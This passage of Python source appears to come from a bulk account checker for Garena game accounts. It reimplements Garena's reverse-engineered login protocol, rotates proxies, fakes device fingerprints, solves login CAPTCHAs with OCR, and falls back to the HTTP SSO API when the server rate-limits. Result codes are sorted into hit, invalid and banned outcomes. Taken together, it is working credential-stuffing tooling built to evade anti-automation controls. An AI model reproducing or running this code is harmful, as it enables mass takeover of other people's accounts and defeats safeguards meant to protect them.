            url = f"socks5://{user}:{pw}@{ip}:{port}"
        else:
            url = f"socks5://{ip}:{port}"
    else:
        if user and pw:
            url = f"http://{user}:{pw}@{ip}:{port}"
        else:
            url = f"http://{ip}:{port}"
    return {"http": url, "https": url}

def _connect_via_socks5(sock, dest_host: str, dest_port: int, user=None, pw=None):
    """Perform SOCKS5 handshake on an already-connected socket. Raises on failure."""
    def _recv_exact(size: int) -> bytes:
        buf = b''
        while len(buf) < size:
            chunk = sock.recv(size - len(buf))
            if not chunk:
                raise ConnectionError("SOCKS5 proxy closed connection")
            buf += chunk
        return buf

    # Greeting: support NO_AUTH and USER/PASS
    if user and pw:
        sock.sendall(b'\x05\x02\x00\x02')
    else:
        sock.sendall(b'\x05\x01\x00')
    # Server method selection
    resp = _recv_exact(2)
    if resp[0] != 5:
        raise ConnectionError(f"SOCKS5 invalid version: {resp[0]}")
    method = resp[1]
    if method == 0xFF:
        raise ConnectionError("SOCKS5 no acceptable auth method")
    # Username/password auth (sub-negotiation)
    if method == 2:
        if not (user and pw):
            raise ConnectionError("SOCKS5 proxy requires auth but no credentials provided")
        u = user.encode('utf-8')
        p = pw.encode('utf-8')
        auth_req = bytes([1, len(u)]) + u + bytes([len(p)]) + p
        sock.sendall(auth_req)
        auth_resp = _recv_exact(2)
        if auth_resp[1] != 0:
            raise ConnectionError(f"SOCKS5 auth failed: status={auth_resp[1]}")
    elif method != 0:
        raise ConnectionError(f"SOCKS5 unsupported method: {method}")
    # Connect request
    host_enc = dest_host.encode('utf-8')
    req = (b'\x05\x01\x00\x03' +
           bytes([len(host_enc)]) + host_enc +
           struct.pack('>H', dest_port))
    sock.sendall(req)
    # Connect response: VER, REP, RSV, ATYP, BND.ADDR, BND.PORT.
    head = _recv_exact(4)
    if head[0] != 5:
        raise ConnectionError(f"SOCKS5 invalid response version: {head[0]}")
    if head[1] != 0:
        _socks5_errors = {
            1: 'general failure', 2: 'connection not allowed', 3: 'network unreachable',
            4: 'host unreachable', 5: 'connection refused', 6: 'TTL expired',
            7: 'command not supported', 8: 'address type not supported',
        }
        raise ConnectionError(f"SOCKS5 connect error: {_socks5_errors.get(head[1], head[1])}")
    atyp = head[3]
    if atyp == 1:
        _recv_exact(4)
    elif atyp == 3:
        addr_len = _recv_exact(1)[0]
        _recv_exact(addr_len)
    elif atyp == 4:
        _recv_exact(16)
    else:
        raise ConnectionError(f"SOCKS5 unsupported address type: {atyp}")
    _recv_exact(2)


def _connect_via_proxy(proxy, dest_host: str, dest_port: int, timeout: int = 20):
    """Create a TCP socket tunneled through a proxy.
    Auto-detects SOCKS5 vs HTTP CONNECT by probing SOCKS5 first.
    Falls back to HTTP CONNECT if SOCKS5 handshake fails.
    Caches detected proxy type per (ip, port) to skip re-probing.
    """
    import base64
    ip, port, user, pw = proxy
    key = (ip, port)
    cached_type = _proxy_type_cache.get(key)

    def _try_socks5():
        s = None
        try:
            s = _make_fast_socket(timeout)
            s.connect((ip, port))
            _connect_via_socks5(s, dest_host, dest_port, user, pw)
            return s
        except Exception:
            try:
                if s:
                    s.close()
            except Exception:
                pass
            raise

    def _try_http_connect():
        s = None
        try:
            s = _make_fast_socket(timeout)
            s.connect((ip, port))
            connect_line = f"CONNECT {dest_host}:{dest_port} HTTP/1.1\r\nHost: {dest_host}:{dest_port}\r\n"
            if user and pw:
                cred = base64.b64encode(f"{user}:{pw}".encode()).decode()
                connect_line += f"Proxy-Authorization: Basic {cred}\r\n"
            connect_line += "\r\n"
            s.sendall(connect_line.encode())
            resp = b''
            while b'\r\n\r\n' not in resp:
                chunk = s.recv(4096)
                if not chunk:
                    raise ConnectionError("Proxy closed connection")
                resp += chunk
                if len(resp) > 8192:
                    raise ConnectionError("Proxy CONNECT response too large")
            status_line = resp.split(b'\r\n')[0].decode(errors='replace')
            if not re.match(r"^HTTP/\d(?:\.\d)?\s+200\b", status_line):
                raise ConnectionError(f"Proxy CONNECT failed: {status_line}")
            return s
        except Exception:
            try:
                if s:
                    s.close()
            except Exception:
                pass
            raise

    # Use cached type if known
    if cached_type == 'socks5':
        try:
            return _try_socks5()
        except Exception:
            s = _try_http_connect()
            with _proxy_type_lock:
                _proxy_type_cache[key] = 'http'
            return s
    if cached_type == 'http':
        try:
            return _try_http_connect()
        except Exception:
            s = _try_socks5()
            with _proxy_type_lock:
                _proxy_type_cache[key] = 'socks5'
            return s

    prefer_http = _guess_proxy_type(port) == "http"
    if prefer_http:
        first, second = _try_http_connect, _try_socks5
        ok_type, fail_type = "http", "socks5"
    else:
        first, second = _try_socks5, _try_http_connect
        ok_type, fail_type = "socks5", "http"
    try:
        s = first()
        with _proxy_type_lock:
            _proxy_type_cache[key] = ok_type
        return s
    except Exception:
        pass
    s = second()
    with _proxy_type_lock:
        _proxy_type_cache[key] = fail_type
    return s


def _connect_garena_via_proxy(proxy, timeout: int = 20):
    """Tunnel through proxy to Garena, trying hostname + known IPs."""
    last_exc = None
    for dest in _garena_connect_targets():
        try:
            return _connect_via_proxy(proxy, dest, PORT, timeout), dest
        except Exception as exc:
            last_exc = exc
            continue
    if last_exc:
        raise last_exc
    raise ConnectionError("No Garena connect target")

# ── Protocol constants ──────────────────────────────────────────────────────
CLIENT_PLATFORM_ANDROID = 17
CLIENT_VERSION          = 283
CLIENT_TYPE             = 4352
CMD_LOGIN_PREPARE       = 256
CMD_LOGIN               = 257
CMD_LOGIN_INFO_GET      = 276
CMD_USER_BASIC_INFO_LIST_GET = 289
CMD_USER_FULL_INFO_LIST_GET  = 291
CMD_USER_GPP_INFO_LIST_GET   = 337
CMD_USER_ACCOUNT_INFO_GET    = 342
CMD_SSO_KEY_GET         = 442
CMD_SESSION_TOKEN_GET   = 278   # HTTP session_key for account/init & garenaapp APIs
CMD_APP_OAUTH_LOGIN     = 439
CMD_FB_USER_INFO_GET    = 467
CMD_C2S_REQUEST         = 2
LIEN_QUAN_APP_ID        = 100054
PACKET_VERSION          = (CLIENT_PLATFORM_ANDROID << 24) + CLIENT_VERSION
# Per-command TCP timeout (seconds) — tránh 1 cmd treo làm mất sso_key phía sau
_TCP_CMD_TIMEOUT = 6

CLIENT_ID_MASK = 4354
_pkt_counter   = random.randint(0, 0x3FFFFF)
_pkt_counter_lock = __import__('threading').Lock()

DEVICE_PROFILES = [
    "SM-S938B ;Android 15;vi;vn;",       # Galaxy S25 Ultra
    "SM-S928B ;Android 14;vi;vn;",       # Galaxy S24 Ultra
    "SM-S918B ;Android 13;vi;vn;",       # Galaxy S23 Ultra
    "SM-S908E ;Android 13;vi;vn;",       # Galaxy S22 Ultra
    "SM-G998B ;Android 12;vi;vn;",       # Galaxy S21 Ultra
    "SM-F946B ;Android 14;vi;vn;",       # Galaxy Z Fold5
    "SM-F956B ;Android 14;vi;vn;",       # Galaxy Z Fold6
    "SM-A556E ;Android 14;vi;vn;",       # Galaxy A55
    "SM-A546E ;Android 13;vi;vn;",       # Galaxy A54
    "SM-A525F ;Android 12;vi;vn;",       # Galaxy A52
    "Pixel 9 Pro ;Android 15;vi;vn;",
    "Pixel 8 Pro ;Android 14;vi;vn;",
    "Pixel 8 ;Android 14;vi;vn;",
    "Pixel 7 ;Android 13;vi;vn;",
    "CPH2581 ;Android 14;vi;vn;",        # OnePlus 12
    "CPH2653 ;Android 15;vi;vn;",        # OnePlus 13
    "24030PN60G ;Android 14;vi;vn;",     # Xiaomi 14 Ultra
    "23127PN0CG ;Android 14;vi;vn;",     # Xiaomi 14
    "24129PN74G ;Android 15;vi;vn;",     # Xiaomi 15
    "23049PCD8G ;Android 14;vi;vn;",     # POCO F5
    "23113RKC6G ;Android 14;vi;vn;",     # POCO X6 Pro
    "M2102J20SG ;Android 11;vi;vn;",     # POCO X3 Pro
    "CPH2609 ;Android 14;vi;vn;",        # OPPO Find X7
    "CPH2573 ;Android 14;vi;vn;",        # OPPO Reno11
    "V2324A ;Android 14;vi;vn;",         # vivo X100 Pro
    "V2343 ;Android 14;vi;vn;",          # vivo V30
    "RMX3851 ;Android 14;vi;vn;",        # realme GT 6
    "RMX3370 ;Android 12;vi;vn;",        # realme GT Neo 2
]

MSDK_VERSIONS = ["5.12.1", "5.12.0", "5.11.2", "5.10.0"]
CHROME_MOBILE_VERSIONS = ["136.0.7103.87", "135.0.7049.111", "134.0.6998.136", "133.0.6943.121"]
CHROME_DESKTOP_VERSIONS = ["136.0.7103.114", "135.0.7049.115", "134.0.6998.178", "133.0.6943.142"]
DESKTOP_UA_PLATFORMS = [
    "Windows NT 10.0; Win64; x64",
    "Windows NT 10.0; WOW64",
    "Macintosh; Intel Mac OS X 14_6_1",
    "X11; Linux x86_64",
]
def _begin_check_context(account: str, password: str = "", acc_idx: int = -1) -> None:
    """Stable per-account device fingerprint (UA + device_id) for one check session."""
    seed_src = f"{account}:{password}:{acc_idx}"
    seed = int(hashlib.md5(seed_src.encode("utf-8")).hexdigest()[:8], 16)
    rng = random.Random(seed)
    profile = rng.choice(DEVICE_PROFILES)
    model = profile.split(";", 1)[0].strip()
    android = "Android 14"
    m = re.search(r"Android\s+\d+", profile)
    if m:
        android = m.group(0)
    chrome = rng.choice(CHROME_MOBILE_VERSIONS)
    msdk_ver = rng.choice(MSDK_VERSIONS)
    _thread_ctx.device_profile = profile
    _thread_ctx.device_id = hashlib.md5(seed_src.encode("utf-8")).digest()
    _thread_ctx.msdk_ua = f"GarenaMSDK/{msdk_ver}({profile})"
    _thread_ctx.android_ua = (
        f"Mozilla/5.0 (Linux; {android}; {model}) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome} Mobile Safari/537.36"
    )


def _ctx_device_id() -> bytes:
    dev_id = getattr(_thread_ctx, "device_id", None)
    if isinstance(dev_id, (bytes, bytearray)) and len(dev_id) == 16:
        return bytes(dev_id)
    return os.urandom(16)


def _random_device_profile() -> str:
    profile = getattr(_thread_ctx, "device_profile", None)
    if profile:
        return profile
    return random.choice(DEVICE_PROFILES)


def _random_garena_msdk_ua() -> str:
    ua = getattr(_thread_ctx, "msdk_ua", None)
    if ua:
        return ua
    return f"GarenaMSDK/{random.choice(MSDK_VERSIONS)}({_random_device_profile()})"


def _random_android_browser_ua() -> str:
    ua = getattr(_thread_ctx, "android_ua", None)
    if ua:
        return ua
    profile = _random_device_profile()
    model = profile.split(";", 1)[0].strip()
    android = "Android 14"
    m = re.search(r"Android\s+\d+", profile)
    if m:
        android = m.group(0)
    chrome = random.choice(CHROME_MOBILE_VERSIONS)
    return f"Mozilla/5.0 (Linux; {android}; {model}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome} Mobile Safari/537.36"


def _random_desktop_browser_ua() -> str:
    platform = random.choice(DESKTOP_UA_PLATFORMS)
    chrome = random.choice(CHROME_DESKTOP_VERSIONS)
    return f"Mozilla/5.0 ({platform}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome} Safari/537.36"


def _next_id() -> int:
    global _pkt_counter
    with _pkt_counter_lock:
        _pkt_counter = (_pkt_counter + 1) & 0x7FFFFFFF
        return CLIENT_ID_MASK | _pkt_counter

# ── XTEA-CBC (little-endian blocks, matching Android JNI libcrypt.so) ────────
_XTEA_DELTA  = 0x9E3779B9
_XTEA_ROUNDS = 32

def _mix(v: int) -> int:
    """((v << 4) ^ (v >> 5)) truncated to 32 bits, matching C uint32_t shift."""
    return ((v << 4) & 0xFFFFFFFF) ^ (v >> 5)

def _xtea_enc_block(v0: int, v1: int, key: bytes):
    k = struct.unpack('<4I', key)
    s = 0
    for _ in range(_XTEA_ROUNDS):
        v0 = (v0 + (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s  = (s + _XTEA_DELTA) & 0xFFFFFFFF
        v1 = (v1 + (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1

def _xtea_dec_block(v0: int, v1: int, key: bytes):
    k = struct.unpack('<4I', key)
    s = (_XTEA_DELTA * _XTEA_ROUNDS) & 0xFFFFFFFF
    for _ in range(_XTEA_ROUNDS):
        v1 = (v1 - (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s  = (s - _XTEA_DELTA) & 0xFFFFFFFF
        v0 = (v0 - (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1

def xtea_encrypt(data: bytes, key: bytes) -> bytes:
    """XTEA-CBC encrypt matching libcrypt.so: [E(R)][CBC blocks][check block]
    - First 8 bytes = E_ECB(R) where R is random
    - CBC uses E(R) as the initial chaining value
    - Check block = E_ECB(last_CT ^ (R + sum_of_all_PT_blocks)), 64-bit LE addition
    """
    pad  = 8 - len(data) % 8
    data = data + bytes([pad] * pad)

    # Generate random R, encrypt it as first output block
    R = struct.unpack('<Q', os.urandom(8))[0]
    R_bytes = struct.pack('<Q', R)
    enc_R = struct.pack('<2I', *_xtea_enc_block(*struct.unpack('<2I', R_bytes), key))

    # CBC encrypt with E(R) as initial chain value
    prev = enc_R
    out  = bytearray(enc_R)       # first 8 bytes = E(R)
    pt_sum = R                    # accumulate R + all PT blocks
    last_ct = enc_R
    for i in range(0, len(data), 8):
        pt_block = data[i:i+8]
        pt_sum = (pt_sum + struct.unpack('<Q', pt_block)[0]) & 0xFFFFFFFFFFFFFFFF
        blk  = bytes(a ^ b for a, b in zip(pt_block, prev))
        v0, v1 = _xtea_enc_block(*struct.unpack('<2I', blk), key)
        prev = struct.pack('<2I', v0, v1)
        last_ct = prev
        out.extend(prev)

    # Check block = E_ECB(last_CT ^ pt_sum)
    last_ct_val = struct.unpack('<Q', last_ct)[0]
    check_input = last_ct_val ^ pt_sum
    check_bytes = struct.pack('<Q', check_input)
    check_enc = struct.pack('<2I', *_xtea_enc_block(*struct.unpack('<2I', check_bytes), key))
    out.extend(check_enc)
    return bytes(out)

def xtea_decrypt(data: bytes, key: bytes) -> bytes:
    """XTEA-CBC decrypt. Format: [E(R)][CBC blocks][check block]. Strip check, use E(R) as IV."""
    if len(data) < 24 or len(data) % 8 != 0:
        return data
    iv   = data[:8]             # E(R) — used as CBC chain start
    body = data[8:-8]           # CBC ciphertext (strip check block)
    out  = bytearray()
    prev = iv
    for i in range(0, len(body), 8):
        blk  = body[i:i+8]
        v0, v1 = _xtea_dec_block(*struct.unpack('<2I', blk), key)
        plain = bytes(a ^ b for a, b in zip(struct.pack('<2I', v0, v1), prev))
        out.extend(plain)
        prev = blk
    # Strip PKCS7 padding
    if out:
        pad = out[-1]
        if 1 <= pad <= 8 and all(b == pad for b in out[-pad:]):
            out = out[:-pad]
    return bytes(out)

# ── Minimal protobuf encode/decode ────────────────────────────────────────────
def _varint_enc(n: int) -> bytes:
    out = bytearray()
    while n > 0x7F:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n & 0x7F)
    return bytes(out)

def _pf_varint(tag: int, n: int) -> bytes:
    return _varint_enc((tag << 3) | 0) + _varint_enc(n)

def _pf_bytes(tag: int, b: bytes) -> bytes:
    return _varint_enc((tag << 3) | 2) + _varint_enc(len(b)) + b

def _pf_str(tag: int, s: str) -> bytes:
    return _pf_bytes(tag, s.encode('utf-8'))

def _proto_decode(data: bytes) -> dict:
    """Decode protobuf fields. Repeated tags accumulate as lists."""
    fields = {}
    pos = 0

    def _store(fn, val):
        if fn in fields:
            prev = fields[fn]
            if isinstance(prev, list):
                prev.append(val)
            else:
                fields[fn] = [prev, val]
        else:
            fields[fn] = val

    while pos < len(data):
        try:
            key = 0; shift = 0
            while True:
                b = data[pos]; pos += 1
                key |= (b & 0x7F) << shift
                if not (b & 0x80): break
                shift += 7
            fn, wt = key >> 3, key & 7
            if wt == 0:
                val = 0; shift = 0
                while True:
                    b = data[pos]; pos += 1
                    val |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                _store(fn, val)
            elif wt == 2:
                ln = 0; shift = 0
                while True:
                    b = data[pos]; pos += 1
                    ln |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                _store(fn, data[pos:pos+ln])
                pos += ln
            else:
                break
        except IndexError:
            break
    return fields


def _proto_get(fields: dict, tag: int, default=None):
    """Get last value for a field (handles repeated list values)."""
    v = fields.get(tag, default)
    if isinstance(v, list):
        return v[-1] if v else default
    return v


def _proto_get_all(fields: dict, tag: int) -> list:
    """Get all values for a (possibly repeated) field."""
    v = fields.get(tag)
    if v is None:
        return []
    return v if isinstance(v, list) else [v]

# ── TCP framing ───────────────────────────────────────────────────────────────
def _build_frame(cmd: int, body: bytes) -> bytes:
    """Wire format: [4B LE total] [2B BE header_len] [ClientPacketHeader proto] [body proto]"""
    hdr = (
        _pf_varint(1, PACKET_VERSION)   +   # version
        _pf_varint(2, _next_id())       +   # id
        _pf_varint(3, CMD_C2S_REQUEST)  +   # command_type
        _pf_varint(4, cmd)              +   # command
        _pf_varint(6, int(time.time()))     # timestamp
    )
    payload = struct.pack('>H', len(hdr)) + hdr + body
    return struct.pack('<I', len(payload)) + payload

def _recvall(sock, n: int) -> bytes:
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("Connection dropped")
        buf += chunk
    return buf

def _recv_frame(sock) -> tuple:
    """Returns (header_fields_dict, body_bytes)"""
    size    = struct.unpack('<I', _recvall(sock, 4))[0]
    payload = _recvall(sock, size)
    hdr_len = struct.unpack('>H', payload[:2])[0]
    raw_hdr = _proto_decode(payload[2:2+hdr_len])
    # Scalar-normalize header tags (version/id/cmd/result/timestamp)
    hdr = {k: (_proto_get(raw_hdr, k) if isinstance(v, list) else v)
           for k, v in raw_hdr.items()}
    body    = payload[2+hdr_len:]
    return hdr, body

def _recv_cmd_frame(sock, target_cmd: int, max_tries: int = 5) -> tuple:
    """Read frames until target command is found (skip spontaneous pushes)."""
    last_hdr, last_body = {5: -1}, b''
    for _ in range(max_tries):
        hdr, body = _recv_frame(sock)
        last_hdr, last_body = hdr, body
        if hdr.get(4, 0) == target_cmd:
            return hdr, body
    return last_hdr, last_body

# ── Login messages ────────────────────────────────────────────────────────────
def _account_type(account: str) -> int:
    if account.isdigit():
        return 3   # ACCOUNT_MOBILE
    if '@' in account:
        return 2   # ACCOUNT_EMAIL
    try:
        int(account)
        return 0   # ACCOUNT_UID
    except ValueError:
        return 1   # ACCOUNT_USERNAME

def _build_login_prepare(account: str, rand_key: bytes, captcha_key: str = "", captcha: str = "") -> bytes:
    inner = (
        _pf_varint(1, 0)                      +  # auth_type = AUTH_PASSWORD
        _pf_varint(2, _account_type(account)) +  # account_type
        _pf_str(3, account)                   +  # account
        _pf_varint(4, CLIENT_TYPE)            +  # client_type
        _pf_varint(5, CLIENT_VERSION)            # client_version
    )
    if captcha_key:
        inner += _pf_str(7, captcha_key)
    if captcha:
        inner += _pf_str(8, captcha)
        
    enc = xtea_encrypt(inner, rand_key)
    return _pf_bytes(1, rand_key) + _pf_bytes(2, enc)

def _solve_garena_captcha(proxy_dict=None):
    """Generate key, download image and solve using ensemble (4 methods + majority vote)."""
    if ddddocr is None or not HAS_REQUESTS:
        return "", ""
    
    captcha_key = str(uuid.uuid4()).replace("-", "")
    url = f"http://captcha.garena.com/image?key={captcha_key}"
    if not _QUIET_BULK:
        with _print_lock:
            print(_c(C.YELLOW, f"  [+] CAPTCHA URL: {url}"))
    
    try:
        resp = _requests.get(url, proxies=proxy_dict, timeout=5, verify=False)
        if resp.status_code != 200:
            return "", ""
        
        content = resp.content
        
        if cv2 is not None and _np is not None:
            try:
                from collections import Counter
                nparr = _np.frombuffer(content, _np.uint8)
                img_color = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
                
                # Resize 3x de tang do chinh xac OCR
                img_color = cv2.resize(img_color, (0, 0), fx=3, fy=3,
                                       interpolation=cv2.INTER_CUBIC)
                img_gray = cv2.cvtColor(img_color, cv2.COLOR_BGR2GRAY)
                
                ocr = ddddocr.DdddOcr(show_ad=False, beta=True)
                results = []
                
                # Phuong phap 1: Anh goc mau (khong xu ly)
                _, buf1 = cv2.imencode('.png', img_color)
                r1 = ocr.classification(buf1.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r1.upper()))
                
                # Phuong phap 2: HSV mask mau xanh lam (100-130)
                hsv = cv2.cvtColor(img_color, cv2.COLOR_BGR2HSV)
                mask = cv2.inRange(hsv, _np.array([90, 50, 50]), _np.array([130, 255, 255]))
                final2 = cv2.bitwise_not(mask)
                _, buf2 = cv2.imencode('.png', final2)
                r2 = ocr.classification(buf2.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r2.upper()))
                
                # Phuong phap 3: Adaptive Threshold (tot voi nhieu duong ke)
                blur = cv2.GaussianBlur(img_gray, (3, 3), 0)
                thresh3 = cv2.adaptiveThreshold(blur, 255,
                                                cv2.ADAPTIVE_THRESH_GAUSSIAN_C,
                                                cv2.THRESH_BINARY_INV, 15, 6)
                final3 = cv2.bitwise_not(thresh3)
                _, buf3 = cv2.imencode('.png', final3)
                r3 = ocr.classification(buf3.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r3.upper()))
                
                # Phuong phap 4: Otsu Threshold
                _, thresh4 = cv2.threshold(img_gray, 0, 255,
                                           cv2.THRESH_BINARY_INV + cv2.THRESH_OTSU)
                final4 = cv2.bitwise_not(thresh4)
                _, buf4 = cv2.imencode('.png', final4)
                r4 = ocr.classification(buf4.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r4.upper()))
                
                # Lay ket qua xuat hien nhieu nhat (majority vote)
                valid = [r for r in results if len(r) >= 5]
                if valid:
                    res = Counter(valid).most_common(1)[0][0]
                else:
                    res = Counter(results).most_common(1)[0][0]
                
                return captcha_key, res
            except Exception:
                pass
        
        # Fallback: Pillow neu khong co OpenCV
        if Image is not None:
            try:
                img = Image.open(BytesIO(content)).convert('L')
                img = img.filter(ImageFilter.MedianFilter(size=3))
                img = img.point(lambda p: 0 if p < 140 else 255)
                buf = BytesIO()
                img.save(buf, format='PNG')
                content = buf.getvalue()
            except Exception:
                pass
        
        ocr = ddddocr.DdddOcr(show_ad=False)
        res = ocr.classification(content)
        if res:
            res = re.sub(r'[^A-Z0-9]', '', res.upper())
        return captcha_key, res
    except Exception:
        pass
    return "", ""


def _derive_login_key(password: str, salt: str, verify_code: str):
    """Matches login/b/b.java 3-arg constructor exactly.
    strA = MD5hex(password)
    xtea_key = SHA256(hex(SHA256(strA + salt)) + verify_code)[:16]
    pw_hash  = strA.encode('ascii')
    """
    md5hex     = hashlib.md5(password.encode('utf-8')).hexdigest()
    inner_raw  = hashlib.sha256((md5hex + salt).encode('utf-8')).digest()
    inner_hex  = inner_raw.hex()
    xtea_key   = hashlib.sha256((inner_hex + verify_code).encode('utf-8')).digest()[:16]
    pw_hash    = md5hex.encode('ascii')
    return xtea_key, pw_hash

# ── Mã lỗi từ GxxData.Constant.Result (login/d.java, AnonymousClass8) ─────────
# result=1 → ERROR_AUTH       → sai mật khẩu (thường ở CMD LOGIN 257, ít gặp ở PREPARE)
# result=2 → ERROR_ACCOUNT_NOT_EXIST → không có tài khoản
# result=3 → ERROR_CAPTCHA    → server yêu cầu CAPTCHA (bị rate-limit/block IP)
# result=4 → ERROR_AUTH_USER_BAN → tài khoản bị ban
# result=5 → ERROR_AUTH_SECURITY_BAN → bị ban bảo mật
# result=101/105/174 → GXX từ chối identity (username không tồn tại trên mconnect /
#   không phải acc Garena GXX / đã xóa / sai định dạng). CHƯA kiểm tra mật khẩu.
_PREPARE_RESULT_MAP = {
    1: "INVALID",   # ERROR_AUTH - sai pass
    2: "NOT_FOUND", # ERROR_ACCOUNT_NOT_EXIST
    3: "CAPTCHA",   # ERROR_CAPTCHA - bị rate-limit, dùng HTTP fallback
    4: "BANNED",    # ERROR_AUTH_USER_BAN
    5: "SEC_BANNED",# ERROR_AUTH_SECURITY_BAN
    101: "MISS",
    105: "MISS",
    174: "MISS",
}
_PREPARE_SKIP_CODES = frozenset({101, 105, 174})
_PREPARE_HTTP_FALLBACK_CODES = frozenset({3, 101, 105, 174})

def _http_login_garena(account: str, password: str, app_id: int = 100054,
                       proxy=None, timeout: int = 15) -> dict:
    """HTTP API login fallback - dùng khi TCP bị CAPTCHA (result=3).

    Thử lần lượt:
      1) prelogin AES (app_id=10100 Account Center) → session_key + access_token
      2) plain MD5 login (legacy MSDK / game app_id)

    Trả về dict với access_token / session_key / open_id nếu thành công,
    hoặc {'error': ..., 'error_code': ...} nếu thất bại.
    """
    if not HAS_REQUESTS:
        return {'error': 'requests not available'}

    def _parse_login_resp(resp) -> dict:
        if resp is None:
            return {}
        # Redirect: access_token / session_key / open_id in Location
        if resp.status_code in (301, 302, 303, 307, 308):
            loc = resp.headers.get('Location', '') or ''
            m = re.search(r'access_token=([^&]+)', loc)
            m_uid = re.search(r'open_id=([^&]+)', loc)
            m_sk = re.search(r'session_key=([^&]+)', loc)
            out = {}
            if m:
                out['access_token'] = urllib.parse.unquote(m.group(1))
            if m_uid:
                out['open_id'] = urllib.parse.unquote(m_uid.group(1))
            if m_sk:
                out['session_key'] = urllib.parse.unquote(m_sk.group(1))
            if out:
                out['_method'] = 'http'
                return out
        if resp.status_code == 200:
            try:
                data = resp.json()
            except Exception:
                data = None
            if isinstance(data, dict):
                if data.get('access_token') or data.get('session_key') or data.get('uid'):
                    out = {'_method': 'http'}
                    if data.get('access_token'):
                        out['access_token'] = data['access_token']
                    if data.get('session_key'):
                        out['session_key'] = data['session_key']
                    if data.get('open_id') is not None:
                        out['open_id'] = str(data.get('open_id', ''))
                    if data.get('uid') is not None:
                        out['uid'] = data.get('uid')
                        if 'open_id' not in out:
                            out['open_id'] = str(data.get('uid'))
                    # session_key alone is enough for account center (HIT)
                    if out.get('access_token') or out.get('session_key'):
                        return out
                return {
                    'error': data.get('error_description', data.get('error', 'unknown')),
                    'error_code': data.get('error', ''),
                }
        return {}

    md5pw = hashlib.md5(password.encode('utf-8')).hexdigest()
    headers = {
        'User-Agent': _random_garena_msdk_ua(),
        'Accept': 'application/json',
    }
    proxies = _get_http_proxies(proxy)
    last_err = {'error': 'http_login_failed'}

    # ── Path 1: prelogin AES @ app_id 10100 (stable for account center) ──
    try:
        sess = _requests.Session()
        sess.verify = False
        if proxies:
            sess.proxies = proxies
        pre = sess.get(
            "https://sso.garena.com/api/prelogin",
            params={
                "account": account,
                "format": "json",
                "id": str(int(time.time() * 1000)),
                "app_id": "10100",
            },
            headers=headers,
            timeout=timeout,
        )
        pdata = {}
        try:
            pdata = pre.json() if pre.status_code == 200 else {}
        except Exception:
            pdata = {}
        enc_pw = md5pw
        if isinstance(pdata, dict) and pdata.get("v1") and pdata.get("v2"):
            enc = _garena_aes_encode_password(md5pw, str(pdata["v1"]), str(pdata["v2"]))
            if enc:
                enc_pw = enc
        for login_app in ("10100", str(app_id)):
            resp = sess.get(
                "https://sso.garena.com/api/login",
                params={
                    "app_id": login_app,
                    "account": account,
                    "password": enc_pw,
                    "redirect_uri": "https://account.garena.com/",
                    "format": "json",
                    "id": str(int(time.time() * 1000)),
                },
                headers=headers,
                timeout=timeout,
                allow_redirects=False,
            )
            parsed = _parse_login_resp(resp)
            if parsed.get("access_token") or parsed.get("session_key"):
                return parsed
            if parsed.get("error_code"):
                last_err = parsed
    except Exception as exc:
        last_err = {'error': str(exc)}

    # ── Path 2: legacy plain MD5 (some game app_id endpoints) ──
    try:
        resp = _requests.get(
            "https://sso.garena.com/api/login",
            params={
                'app_id': str(app_id),
                'account': account,
                'password': md5pw,
                'redirect_uri': 'https://account.garena.com/',
                'format': 'json',
                'id': str(int(time.time() * 1000)),
            },
            headers=headers,
            timeout=timeout, verify=False,
            proxies=proxies,
            allow_redirects=False,
        )
        parsed = _parse_login_resp(resp)
        if parsed.get("access_token") or parsed.get("session_key"):
            return parsed
        if parsed.get("error_code") or parsed.get("error"):
            return parsed
        return {'error': f'http_status={resp.status_code}'}
    except Exception as exc:
        return last_err if last_err.get('error') else {'error': str(exc)}

def _build_login(account: str, password: str, salt: str, verify_code: str):
    xtea_key, pw_hash = _derive_login_key(password, salt, verify_code)
    user_status_bytes = _pf_varint(2, 4608)    # UserStatus { status=USER_STATUS_MOBILE_ACTIVE }
    # device_id on dinh theo account (xem _begin_check_context)
    device_id = _ctx_device_id()
    inner = (
        _pf_bytes(1, pw_hash)                +  # password_hash (MD5hex as ASCII bytes)
        _pf_varint(2, 0)                     +  # login_mode = LOGIN_NORMAL
        _pf_bytes(3, user_status_bytes)      +  # user_status sub-message
        _pf_bytes(4, device_id)                 # device_id
    )
    enc  = xtea_encrypt(inner, xtea_key)
    body = _pf_bytes(1, enc)                    # LoginRequest.data
    return body, xtea_key

# ── Session-encrypted framing (post-login) ────────────────────────────────────
def _build_enc_frame(cmd: int, body: bytes, session_key: bytes) -> bytes:
    """Build a frame and encrypt payload with session_key (XTEA-CBC)."""
    hdr = (
        _pf_varint(1, PACKET_VERSION)   +
        _pf_varint(2, _next_id())       +
        _pf_varint(3, CMD_C2S_REQUEST)  +
        _pf_varint(4, cmd)              +
        _pf_varint(6, int(time.time()))
    )
    payload = struct.pack('>H', len(hdr)) + hdr + body
    enc_payload = xtea_encrypt(payload, session_key)
    return struct.pack('<I', len(enc_payload)) + enc_payload

def _recv_enc_frame(sock, session_key: bytes) -> tuple:
    """Receive and decrypt a session-encrypted frame."""
    size = struct.unpack('<I', _recvall(sock, 4))[0]
    enc_payload = _recvall(sock, size)
    payload = xtea_decrypt(enc_payload, session_key)
